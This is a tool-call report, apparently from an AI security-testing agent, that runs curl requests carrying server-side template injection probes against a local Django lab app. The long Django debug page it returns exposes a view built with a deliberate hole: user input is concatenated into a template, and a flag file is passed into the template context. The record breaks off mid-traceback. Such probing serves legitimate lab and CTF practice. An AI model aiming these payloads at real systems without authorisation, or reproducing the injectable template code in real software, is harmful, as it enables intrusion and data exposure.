# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-2
- **Identifier**: ssti_probe_urlencoded
- **Call ID**: 3IclsvaG5gzbvQsuQkilamkF11C

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: 'curl -s --noproxy ''*'' -H ''Host: localhost'' ''http://127.0.0.1:32779/greet/?name=%7B%7B7*7%7D%7D'' && echo ''---'' && curl -s --noproxy ''*'' -H ''Host: localhost'' ''http://127.0.0.1:32779/greet/?name=%7B%25+debug+%25%7D'' && echo ''---'' && curl -s --noproxy ''*'' -H ''Host: localhost'' ''http://127.0.0.1:32779/greet/?name=%7B%7Bconfig%7D%7D'''
shell: bash
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Using specified shell: bash
[info] Executing bash login shell with 15 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_3381825837.sh
[info] Stdout(stream):
<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="content-type" content="text/html; charset=utf-8">
  <meta name="robots" content="NONE,NOARCHIVE">
  <title>TemplateSyntaxError
          at /greet/</title>
  <style type="text/css">
    html * { padding:0; margin:0; }
    body * { padding:10px 20px; }
    body * * { padding:0; }
    body { font:small sans-serif; background-color:#fff; color:#000; }
    body>div { border-bottom:1px solid #ddd; }
    h1 { font-weight:normal; }
    h2 { margin-bottom:.8em; }
    h3 { margin:1em 0 .5em 0; }
    h4 { margin:0 0 .5em 0; font-weight: normal; }
    code, pre { font-size: 100%; white-space: pre-wrap; }
    table { border:1px solid #ccc; border-collapse: collapse; width:100%; background:white; }
    tbody td, tbody th { vertical-align:top; padding:2px 3px; }
    thead th {
      padding:1px 6px 1px 3px; background:#fefefe; text-align:left;
      font-weight:normal; font-size:11px; border:1px solid #ddd;
    }
    tbody th { width:12em; text-align:right; color:#666; padding-right:.5em; }
    table.vars { margin:5px 0 2px 40px; }
    table.vars td, table.req td { font-family:monospace; }
    table td.code { width:100%; }
    table td.code pre { overflow:hidden; }
    table.source th { color:#666; }
    table.source td { font-family:monospace; white-space:pre; border-bottom:1px solid #eee; }
    ul.traceback { list-style-type:none; color: #222; }
    ul.traceback li.frame { padding-bottom:1em; color:#4f4f4f; }
    ul.traceback li.user { background-color:#e0e0e0; color:#000 }
    div.context { padding:10px 0; overflow:hidden; }
    div.context ol { padding-left:30px; margin:0 10px; list-style-position: inside; }
    div.context ol li { font-family:monospace; white-space:pre; color:#777; cursor:pointer; padding-left: 2px; }
    div.context ol li pre { display:inline; }
    div.context ol.context-line li { color:#464646; background-color:#dfdfdf; padding: 3px 2px; }
    div.context ol.context-line li span { position:absolute; right:32px; }
    .user div.context ol.context-line li { background-color:#bbb; color:#000; }
    .user div.context ol li { color:#666; }
    div.commands { margin-left: 40px; }
    div.commands a { color:#555; text-decoration:none; }
    .user div.commands a { color: black; }
    #summary { background: #ffc; }
    #summary h2 { font-weight: normal; color: #666; }
    #explanation { background:#eee; }
    #template, #template-not-exist { background:#f6f6f6; }
    #template-not-exist ul { margin: 0 0 10px 20px; }
    #template-not-exist .postmortem-section { margin-bottom: 3px; }
    #unicode-hint { background:#eee; }
    #traceback { background:#eee; }
    #requestinfo { background:#f6f6f6; padding-left:120px; }
    #summary table { border:none; background:transparent; }
    #requestinfo h2, #requestinfo h3 { position:relative; margin-left:-100px; }
    #requestinfo h3 { margin-bottom:-1em; }
    .error { background: #ffc; }
    .specific { color:#cc3300; font-weight:bold; }
    h2 span.commands { font-size:.7em; font-weight:normal; }
    span.commands a:link {color:#5E5694;}
    pre.exception_value { font-family: sans-serif; color: #575757; font-size: 1.5em; margin: 10px 0 10px 0; }
    .append-bottom { margin-bottom: 10px; }
    .fname { user-select: all; }
  </style>
  
  <script>
    function hideAll(elems) {
      for (var e = 0; e < elems.length; e++) {
        elems[e].style.display = 'none';
      }
    }
    window.onload = function() {
      hideAll(document.querySelectorAll('table.vars'));
      hideAll(document.querySelectorAll('ol.pre-context'));
      hideAll(document.querySelectorAll('ol.post-context'));
      hideAll(document.querySelectorAll('div.pastebin'));
    }
    function toggle() {
      for (var i = 0; i < arguments.length; i++) {
        var e = document.getElementById(arguments[i]);
        if (e) {
          e.style.display = e.style.display == 'none' ? 'block': 'none';
        }
      }
      return false;
    }
    function varToggle(link, id) {
      toggle('v' + id);
      var s = link.getElementsByTagName('span')[0];
      var uarr = String.fromCharCode(0x25b6);
      var darr = String.fromCharCode(0x25bc);
      s.textContent = s.textContent == uarr ? darr : uarr;
      return false;
    }
    function switchPastebinFriendly(link) {
      s1 = "Switch to copy-and-paste view";
      s2 = "Switch back to interactive view";
      link.textContent = link.textContent.trim() == s1 ? s2: s1;
      toggle('browserTraceback', 'pastebinTraceback');
      return false;
    }
  </script>
  
</head>
<body>
<div id="summary">
  <h1>TemplateSyntaxError
       at /greet/</h1>
  <pre class="exception_value">Could not parse the remainder: &#x27;*7&#x27; from &#x27;7*7&#x27;</pre>
  <table class="meta">

    <tr>
      <th>Request Method:</th>
      <td>GET</td>
    </tr>
    <tr>
      <th>Request URL:</th>
      <td>http://localhost/greet/?name=%7B%7B7*7%7D%7D</td>
    </tr>

    <tr>
      <th>Django Version:</th>
      <td>3.2</td>
    </tr>

    <tr>
      <th>Exception Type:</th>
      <td>TemplateSyntaxError</td>
    </tr>


    <tr>
      <th>Exception Value:</th>
      <td><pre>Could not parse the remainder: &#x27;*7&#x27; from &#x27;7*7&#x27;</pre></td>
    </tr>


    <tr>
      <th>Exception Location:</th>
      <td><span class="fname">/usr/local/lib/python3.9/site-packages/django/template/base.py</span>, line 662, in __init__</td>
    </tr>

    <tr>
      <th>Python Executable:</th>
      <td>/usr/local/bin/python</td>
    </tr>
    <tr>
      <th>Python Version:</th>
      <td>3.9.25</td>
    </tr>
    <tr>
      <th>Python Path:</th>
      <td><pre>[&#x27;/app&#x27;,
 &#x27;/usr/local/lib/python39.zip&#x27;,
 &#x27;/usr/local/lib/python3.9&#x27;,
 &#x27;/usr/local/lib/python3.9/lib-dynload&#x27;,
 &#x27;/usr/local/lib/python3.9/site-packages&#x27;,
 &#x27;/usr/local/lib/python3.9/site-packages/setuptools/_vendor&#x27;]</pre></td>
    </tr>
    <tr>
      <th>Server time:</th>
      <td>Thu, 03 Dec 2026 06:39:08 +0000</td>
    </tr>
  </table>
</div>



<div id="template">
   <h2>Error during template rendering</h2>
   <p>In template <code>&lt;unknown source&gt;</code>, error at line <strong>1</strong></p>
   <h3>Could not parse the remainder: &#x27;*7&#x27; from &#x27;7*7&#x27;</h3>
   <table class="source cut-top
      ">
   
   
   <tr class="error"><th>1</th>
     <td>&lt;html&gt;&lt;body&gt;&lt;h1&gt;Hello, <span class="specific">{{7*7}}</span>&lt;/h1&gt;&lt;/body&gt;&lt;/html&gt;</td>
   </tr>
   
   
   </table>
</div>


<div id="traceback">
  <h2>Traceback <span class="commands"><a href="#" onclick="return switchPastebinFriendly(this);">
    Switch to copy-and-paste view</a></span>
  </h2>
  <div id="browserTraceback">
    <ul class="traceback">
      
        
        <li class="frame django">
          
            <code class="fname">/usr/local/lib/python3.9/site-packages/django/core/handlers/exception.py</code>, line 47, in inner
          

          
            <div class="context" id="c140101532074048">
              
                <ol start="40" class="pre-context" id="pre140101532074048">
                
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre>                response = await sync_to_async(response_for_exception, thread_sensitive=False)(request, exc)</pre></li>
                
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre>            return response</pre></li>
                
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre>        return inner</pre></li>
                
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre>    else:</pre></li>
                
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre>        @wraps(get_response)</pre></li>
                
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre>        def inner(request):</pre></li>
                
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre>            try:</pre></li>
                
                </ol>
              
              <ol start="47" class="context-line">
                <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre>                response = get_response(request)</pre> <span>…</span></li>
              </ol>
              
                <ol start='48' class="post-context" id="post140101532074048">
                  
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre>            except Exception as exc:</pre></li>
                  
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre>                response = response_for_exception(request, exc)</pre></li>
                  
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre>            return response</pre></li>
                  
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre>        return inner</pre></li>
                  
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre></pre></li>
                  
                  <li onclick="toggle('pre140101532074048', 'post140101532074048')"><pre></pre></li>
                  
              </ol>
              
            </div>
          

          
            <div class="commands">
                
                    <a href="#" onclick="return varToggle(this, '140101532074048')"><span>&#x25b6;</span> Local vars</a>
                
            </div>
            <table class="vars" id="v140101532074048">
              <thead>
                <tr>
                  <th>Variable</th>
                  <th>Value</th>
                </tr>
              </thead>
              <tbody>
                
                  <tr>
                    <td>exc</td>
                    <td class="code"><pre>TemplateSyntaxError(&quot;Could not parse the remainder: &#x27;*7&#x27; from &#x27;7*7&#x27;&quot;)</pre></td>
                  </tr>
                
                  <tr>
                    <td>get_response</td>
                    <td class="code"><pre>&lt;bound method BaseHandler._get_response of &lt;django.core.handlers.wsgi.WSGIHandler object at 0x7f6bef018e20&gt;&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>request</td>
                    <td class="code"><pre>&lt;WSGIRequest: GET &#x27;/greet/?name=%7B%7B7*7%7D%7D&#x27;&gt;</pre></td>
                  </tr>
                
              </tbody>
            </table>
          
        </li>
      
        
        <li class="frame django">
          
            <code class="fname">/usr/local/lib/python3.9/site-packages/django/core/handlers/base.py</code>, line 181, in _get_response
          

          
            <div class="context" id="c140101532076544">
              
                <ol start="174" class="pre-context" id="pre140101532076544">
                
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre></pre></li>
                
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre>        if response is None:</pre></li>
                
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre>            wrapped_callback = self.make_view_atomic(callback)</pre></li>
                
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre>            # If it is an asynchronous view, run it in a subthread.</pre></li>
                
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre>            if asyncio.iscoroutinefunction(wrapped_callback):</pre></li>
                
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre>                wrapped_callback = async_to_sync(wrapped_callback)</pre></li>
                
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre>            try:</pre></li>
                
                </ol>
              
              <ol start="181" class="context-line">
                <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre>                response = wrapped_callback(request, *callback_args, **callback_kwargs)</pre> <span>…</span></li>
              </ol>
              
                <ol start='182' class="post-context" id="post140101532076544">
                  
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre>            except Exception as e:</pre></li>
                  
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre>                response = self.process_exception_by_middleware(e, request)</pre></li>
                  
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre>                if response is None:</pre></li>
                  
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre>                    raise</pre></li>
                  
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre></pre></li>
                  
                  <li onclick="toggle('pre140101532076544', 'post140101532076544')"><pre>        # Complain if the view returned None (a common error).</pre></li>
                  
              </ol>
              
            </div>
          

          
            <div class="commands">
                
                    <a href="#" onclick="return varToggle(this, '140101532076544')"><span>&#x25b6;</span> Local vars</a>
                
            </div>
            <table class="vars" id="v140101532076544">
              <thead>
                <tr>
                  <th>Variable</th>
                  <th>Value</th>
                </tr>
              </thead>
              <tbody>
                
                  <tr>
                    <td>callback</td>
                    <td class="code"><pre>&lt;function greet at 0x7f6beea23280&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>callback_args</td>
                    <td class="code"><pre>()</pre></td>
                  </tr>
                
                  <tr>
                    <td>callback_kwargs</td>
                    <td class="code"><pre>{}</pre></td>
                  </tr>
                
                  <tr>
                    <td>middleware_method</td>
                    <td class="code"><pre>&lt;bound method CsrfViewMiddleware.process_view of &lt;django.middleware.csrf.CsrfViewMiddleware object at 0x7f6bee0f32b0&gt;&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>request</td>
                    <td class="code"><pre>&lt;WSGIRequest: GET &#x27;/greet/?name=%7B%7B7*7%7D%7D&#x27;&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>response</td>
                    <td class="code"><pre>None</pre></td>
                  </tr>
                
                  <tr>
                    <td>self</td>
                    <td class="code"><pre>&lt;django.core.handlers.wsgi.WSGIHandler object at 0x7f6bef018e20&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>wrapped_callback</td>
                    <td class="code"><pre>&lt;function greet at 0x7f6beea23280&gt;</pre></td>
                  </tr>
                
              </tbody>
            </table>
          
        </li>
      
        
        <li class="frame user">
          
            <code class="fname">/app/ssti_demo/views.py</code>, line 9, in greet
          

          
            <div class="context" id="c140101532074112">
              
                <ol start="2" class="pre-context" id="pre140101532074112">
                
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre>from django.shortcuts import render</pre></li>
                
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre>from django.template import Template, Context, engines</pre></li>
                
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre>from django.utils.safestring import mark_safe</pre></li>
                
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre></pre></li>
                
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre></pre></li>
                
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre>def greet(request):</pre></li>
                
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre>    engine = engines[&quot;django&quot;]</pre></li>
                
                </ol>
              
              <ol start="9" class="context-line">
                <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre>    template = engine.from_string(&quot;&lt;html&gt;&lt;body&gt;&lt;h1&gt;Hello, &quot;+request.GET.get(&quot;name&quot;)+&quot;&lt;/h1&gt;&lt;/body&gt;&lt;/html&gt;&quot;)</pre> <span>…</span></li>
              </ol>
              
                <ol start='10' class="post-context" id="post140101532074112">
                  
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre>    flag = open(&#x27;/flag.txt&#x27;).read()</pre></li>
                  
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre>    context = {</pre></li>
                  
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre>        &#x27;FLAG&#x27;: flag  # Define and pass the &#x27;my_variable&#x27; variable to the template context</pre></li>
                  
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre>    }</pre></li>
                  
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre>    return HttpResponse(template.render(context, request))</pre></li>
                  
                  <li onclick="toggle('pre140101532074112', 'post140101532074112')"><pre></pre></li>
                  
              </ol>
              
            </div>
          

          
            <div class="commands">
                
                    <a href="#" onclick="return varToggle(this, '140101532074112')"><span>&#x25b6;</span> Local vars</a>
                
            </div>
            <table class="vars" id="v140101532074112">
              <thead>
                <tr>
                  <th>Variable</th>
                  <th>Value</th>
                </tr>
              </thead>
              <tbody>
                
                  <tr>
                    <td>engine</td>
                    <td class="code"><pre>&lt;django.template.backends.django.DjangoTemplates object at 0x7f6beea25760&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>request</td>
                    <td class="code"><pre>&lt;WSGIRequest: GET &#x27;/greet/?name=%7B%7B7*7%7D%7D&#x27;&gt;</pre></td>
                  </tr>
                
              </tbody>
            </table>
          
        </li>
      
        
        <li class="frame django">
          
            <code class="fname">/usr/local/lib/python3.9/site-packages/django/template/backends/django.py</code>, line 30, in from_string
          

          
            <div class="context" id="c140101532076032">
              
                <ol start="23" class="pre-context" id="pre140101532076032">
                
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre>        options.setdefault(&#x27;file_charset&#x27;, &#x27;utf-8&#x27;)</pre></li>
                
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre>        libraries = options.get(&#x27;libraries&#x27;, {})</pre></li>
                
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre>        options[&#x27;libraries&#x27;] = self.get_templatetag_libraries(libraries)</pre></li>
                
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre>        super().__init__(params)</pre></li>
                
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre>        self.engine = Engine(self.dirs, self.app_dirs, **options)</pre></li>
                
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre></pre></li>
                
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre>    def from_string(self, template_code):</pre></li>
                
                </ol>
              
              <ol start="30" class="context-line">
                <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre>        return Template(self.engine.from_string(template_code), self)</pre> <span>…</span></li>
              </ol>
              
                <ol start='31' class="post-context" id="post140101532076032">
                  
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre></pre></li>
                  
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre>    def get_template(self, template_name):</pre></li>
                  
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre>        try:</pre></li>
                  
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre>            return Template(self.engine.get_template(template_name), self)</pre></li>
                  
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre>        except TemplateDoesNotExist as exc:</pre></li>
                  
                  <li onclick="toggle('pre140101532076032', 'post140101532076032')"><pre>            reraise(exc, self)</pre></li>
                  
              </ol>
              
            </div>
          

          
            <div class="commands">
                
                    <a href="#" onclick="return varToggle(this, '140101532076032')"><span>&#x25b6;</span> Local vars</a>
                
            </div>
            <table class="vars" id="v140101532076032">
              <thead>
                <tr>
                  <th>Variable</th>
                  <th>Value</th>
                </tr>
              </thead>
              <tbody>
                
                  <tr>
                    <td>self</td>
                    <td class="code"><pre>&lt;django.template.backends.django.DjangoTemplates object at 0x7f6beea25760&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>template_code</td>
                    <td class="code"><pre>&#x27;&lt;html&gt;&lt;body&gt;&lt;h1&gt;Hello, {{7*7}}&lt;/h1&gt;&lt;/body&gt;&lt;/html&gt;&#x27;</pre></td>
                  </tr>
                
              </tbody>
            </table>
          
        </li>
      
        
        <li class="frame django">
          
            <code class="fname">/usr/local/lib/python3.9/site-packages/django/template/engine.py</code>, line 136, in from_string
          

          
            <div class="context" id="c140101532077248">
              
                <ol start="129" class="pre-context" id="pre140101532077248">
                
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre>        raise TemplateDoesNotExist(name, tried=tried)</pre></li>
                
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre></pre></li>
                
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre>    def from_string(self, template_code):</pre></li>
                
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre>        &quot;&quot;&quot;</pre></li>
                
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre>        Return a compiled Template object for the given template code,</pre></li>
                
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre>        handling template inheritance recursively.</pre></li>
                
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre>        &quot;&quot;&quot;</pre></li>
                
                </ol>
              
              <ol start="136" class="context-line">
                <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre>        return Template(template_code, engine=self)</pre> <span>…</span></li>
              </ol>
              
                <ol start='137' class="post-context" id="post140101532077248">
                  
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre></pre></li>
                  
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre>    def get_template(self, template_name):</pre></li>
                  
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre>        &quot;&quot;&quot;</pre></li>
                  
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre>        Return a compiled Template object for the given template name,</pre></li>
                  
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre>        handling template inheritance recursively.</pre></li>
                  
                  <li onclick="toggle('pre140101532077248', 'post140101532077248')"><pre>        &quot;&quot;&quot;</pre></li>
                  
              </ol>
              
            </div>
          

          
            <div class="commands">
                
                    <a href="#" onclick="return varToggle(this, '140101532077248')"><span>&#x25b6;</span> Local vars</a>
                
            </div>
            <table class="vars" id="v140101532077248">
              <thead>
                <tr>
                  <th>Variable</th>
                  <th>Value</th>
                </tr>
              </thead>
              <tbody>
                
                  <tr>
                    <td>self</td>
                    <td class="code"><pre>&lt;django.template.engine.Engine object at 0x7f6bee1b6b20&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>template_code</td>
                    <td class="code"><pre>&#x27;&lt;html&gt;&lt;body&gt;&lt;h1&gt;Hello, {{7*7}}&lt;/h1&gt;&lt;/body&gt;&lt;/html&gt;&#x27;</pre></td>
                  </tr>
                
              </tbody>
            </table>
          
        </li>
      
        
        <li class="frame django">
          
            <code class="fname">/usr/local/lib/python3.9/site-packages/django/template/base.py</code>, line 155, in __init__
          

          
            <div class="context" id="c140101532077120">
              
                <ol start="148" class="pre-context" id="pre140101532077120">
                
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre>            engine = Engine.get_default()</pre></li>
                
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre>        if origin is None:</pre></li>
                
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre>            origin = Origin(UNKNOWN_SOURCE)</pre></li>
                
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre>        self.name = name</pre></li>
                
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre>        self.origin = origin</pre></li>
                
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre>        self.engine = engine</pre></li>
                
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre>        self.source = str(template_string)  # May be lazy.</pre></li>
                
                </ol>
              
              <ol start="155" class="context-line">
                <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre>        self.nodelist = self.compile_nodelist()</pre> <span>…</span></li>
              </ol>
              
                <ol start='156' class="post-context" id="post140101532077120">
                  
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre></pre></li>
                  
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre>    def __iter__(self):</pre></li>
                  
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre>        for node in self.nodelist:</pre></li>
                  
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre>            yield from node</pre></li>
                  
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre></pre></li>
                  
                  <li onclick="toggle('pre140101532077120', 'post140101532077120')"><pre>    def _render(self, context):</pre></li>
                  
              </ol>
              
            </div>
          

          
            <div class="commands">
                
                    <a href="#" onclick="return varToggle(this, '140101532077120')"><span>&#x25b6;</span> Local vars</a>
                
            </div>
            <table class="vars" id="v140101532077120">
              <thead>
                <tr>
                  <th>Variable</th>
                  <th>Value</th>
                </tr>
              </thead>
              <tbody>
                
                  <tr>
                    <td>engine</td>
                    <td class="code"><pre>&lt;django.template.engine.Engine object at 0x7f6bee1b6b20&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>name</td>
                    <td class="code"><pre>None</pre></td>
                  </tr>
                
                  <tr>
                    <td>origin</td>
                    <td class="code"><pre>&lt;django.template.base.Origin object at 0x7f6bed7b7f70&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>self</td>
                    <td class="code"><pre>&lt;django.template.base.Template object at 0x7f6bed7b7820&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>template_string</td>
                    <td class="code"><pre>&#x27;&lt;html&gt;&lt;body&gt;&lt;h1&gt;Hello, {{7*7}}&lt;/h1&gt;&lt;/body&gt;&lt;/html&gt;&#x27;</pre></td>
                  </tr>
                
              </tbody>
            </table>
          
        </li>
      
        
        <li class="frame django">
          
            <code class="fname">/usr/local/lib/python3.9/site-packages/django/template/base.py</code>, line 193, in compile_nodelist
          

          
            <div class="context" id="c140101532078016">
              
                <ol start="186" class="pre-context" id="pre140101532078016">
                
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre>        tokens = lexer.tokenize()</pre></li>
                
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre>        parser = Parser(</pre></li>
                
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre>            tokens, self.engine.template_libraries, self.engine.template_builtins,</pre></li>
                
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre>            self.origin,</pre></li>
                
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre>        )</pre></li>
                
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre></pre></li>
                
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre>        try:</pre></li>
                
                </ol>
              
              <ol start="193" class="context-line">
                <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre>            return parser.parse()</pre> <span>…</span></li>
              </ol>
              
                <ol start='194' class="post-context" id="post140101532078016">
                  
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre>        except Exception as e:</pre></li>
                  
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre>            if self.engine.debug:</pre></li>
                  
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre>                e.template_debug = self.get_exception_info(e, e.token)</pre></li>
                  
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre>            raise</pre></li>
                  
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre></pre></li>
                  
                  <li onclick="toggle('pre140101532078016', 'post140101532078016')"><pre>    def get_exception_info(self, exception, token):</pre></li>
                  
              </ol>
              
            </div>
          

          
            <div class="commands">
                
                    <a href="#" onclick="return varToggle(this, '140101532078016')"><span>&#x25b6;</span> Local vars</a>
                
            </div>
            <table class="vars" id="v140101532078016">
              <thead>
                <tr>
                  <th>Variable</th>
                  <th>Value</th>
                </tr>
              </thead>
              <tbody>
                
                  <tr>
                    <td>lexer</td>
                    <td class="code"><pre>&lt;django.template.base.DebugLexer object at 0x7f6bed7b7640&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>parser</td>
                    <td class="code"><pre>&lt;django.template.base.Parser object at 0x7f6bed7bfa30&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>self</td>
                    <td class="code"><pre>&lt;django.template.base.Template object at 0x7f6bed7b7820&gt;</pre></td>
                  </tr>
                
                  <tr>
                    <td>tokens</td>
                    <td class="code"><pre>[&lt;django.template.base.Token object at 0x7f6bed7b78e0&gt;,
 &lt;django.template.base.Token object at 0x7f6bed7b7310&gt;,
 &lt;django.template.base.Token object at 0x7f6bed7b7b80&gt;]</pre></td>
                  </tr>
                
              </tbody>
            </table>
          
        </li>
      
        
        <li class="frame django">
          
            <code class="fname">/usr/local/lib/python3.9/site-packages/django/template/base.py</code>, line 449, in parse
          

          
            <div class="context" id="c140101532074816">
              
                <ol start="442" class="pre-context" id="pre140101532074816">
                
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>                self.extend_nodelist(nodelist, TextNode(token.contents), token)</pre></li>
                
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>            elif token.token_type.value == 1:  # TokenType.VAR</pre></li>
                
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>                if not token.contents:</pre></li>
                
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>                    raise self.error(token, &#x27;Empty variable tag on line %d&#x27; % token.lineno)</pre></li>
                
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>                try:</pre></li>
                
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>                    filter_expression = self.compile_filter(token.contents)</pre></li>
                
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>                except TemplateSyntaxError as e:</pre></li>
                
                </ol>
              
              <ol start="449" class="context-line">
                <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>                    raise self.error(token, e)</pre> <span>…</span></li>
              </ol>
              
                <ol start='450' class="post-context" id="post140101532074816">
                  
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>                var_node = VariableNode(filter_expression)</pre></li>
                  
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>                self.extend_nodelist(nodelist, var_node, token)</pre></li>
                  
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>            elif token.token_type.value == 2:  # TokenType.BLOCK</pre></li>
                  
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>                try:</pre></li>
                  
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>                    command = token.contents.split()[0]</pre></li>
                  
                  <li onclick="toggle('pre140101532074816', 'post140101532074816')"><pre>                except IndexError:</pre></li>
                  
              </ol>
              
            </div>
          

          
            <div class="commands">
                
                    <a href="#" onclick="return varToggle(this, '140101532074816')"><span>&#x25b6;</span> Local vars</a>
                
            </div>
            <table class="vars" id="v140101532074816">
              <thead>
                <tr>
                  <th>Variable</th>
                  <th>Value</th>
                </tr>
              </thead>
              <tbody>
                
                  <tr>
                    <td>nodelist</td>
